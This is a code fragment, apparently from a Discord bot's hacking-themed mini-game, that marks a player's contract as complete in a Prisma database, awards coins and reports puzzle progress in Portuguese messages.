        await prisma.hackGame.update({
          where: { id: activeContract.id },
          data: { 
            completed: true,
            success: true
          }
        });
        
        // Adicionar coins da recompensa
        await this.addCoinsToUser(userId, guildId, contractData.payment, prisma);
        
        return `🎉 **Contrato Completado!** "${contractData.title}" - Você ganhou **${contractData.payment} coins**!`;
      }
      
      // Contrato em progresso
      const remaining = contractData.puzzlesRequired - puzzlesSolved;
      return `📋 **Progresso do Contrato:** ${puzzlesSolved}/${contractData.puzzlesRequired} puzzles (${remaining} restantes)`;
      
    } catch (error) {
      console.error('Erro ao verificar progresso do contrato:', error);
      return null;
    }
  }
};